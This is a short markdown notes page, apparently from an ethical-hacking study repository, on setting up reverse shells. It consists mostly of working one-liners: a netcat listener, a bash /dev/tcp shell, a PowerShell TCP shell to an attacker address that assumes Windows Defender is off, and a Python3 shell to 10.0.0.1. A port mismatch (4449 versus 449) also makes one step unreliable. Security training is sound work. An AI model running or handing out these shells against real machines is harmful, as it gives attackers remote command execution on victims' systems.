## Netcat
* Start a port 4449 netcat session on a kali box
  * `nc -nlv -p 449`
* Take note of the IP address, this is what we will be using to exploit target systems with Reverse shells

## Bash Reverse Shell
```bash
/bin/bash -i >& /dev/tcp/ip_address/4449 0>&1
```
![example](https://github.com/bigbulse/Ethical-Hacking/blob/main/eggs.png)

## Leveraging Windows
* Assuming Windows Defender is turned off, you can use this shell to gain access via the netcat session.
* Note: the ip and port need to match the netcat's

```powershell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

## Python3 Reverse Shell
* For use with Linux, replace the ip and port need to match the netcat's

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

## Reflections
* What stood me up was the Python reverse shell. It  proved to be quite finicky with the formatting and needed to be `python3` in order to execute 